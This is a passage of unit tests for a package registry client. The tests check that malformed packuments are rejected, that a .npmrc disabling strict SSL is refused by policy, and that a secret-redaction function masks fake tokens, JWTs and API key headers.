      JSON.stringify({ name: "arr", versions: {}, "dist-tags": ["1.0.0"] }),
    );
  });
  const client = new RegistryClient({ registry: base, userAgent: "test" });
  await expect(client.packument("proto")).rejects.toMatchObject({
    code: "ZYRK_RESOLUTION_FAILED",
  });
  await expect(client.packument("arr")).rejects.toMatchObject({
    code: "ZYRK_RESOLUTION_FAILED",
  });
});

test("project .npmrc rejects case-insensitive strict-ssl=FALSE", async () => {
  const cwd = await dir();
  const home = await dir();
  await writeFile(path.join(cwd, ".npmrc"), "strict-ssl=FALSE\n");
  await expect(
    installRegistry({ cwd, env: { HOME: home }, version: "test" }),
  ).rejects.toMatchObject({ code: "ZYRK_POLICY_DENIED" });
});

test("redactSecrets covers quoted tokens, scoped npmrc JSON, fine-grained PATs, JWTs, and API key headers without mangling key=", () => {
  const jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcDEF123456";
  const pat = "github_pat_" + "A1b2C3d4".repeat(4);
  const sample = [
    '_authToken = "FAKE_QUOTED_TOKEN"',
    '"//registry.npmjs.org/:_authToken": "FAKE_SCOPED_JSON"',
    "X-Api-Key: FAKE_API_HEADER",
    `Bearer ${jwt}`,
    pat,
  ].join("\n");
  const out = redactSecrets(sample);
  expect(out).not.toContain("FAKE_QUOTED_TOKEN");
  expect(out).not.toContain("FAKE_SCOPED_JSON");
  expect(out).not.toContain("FAKE_API_HEADER");
  expect(out).not.toContain(jwt);
  expect(out).not.toContain(pat);
  expect(redactSecrets("key=pkg-cache-entry")).toContain("key=pkg-cache-entry");
});
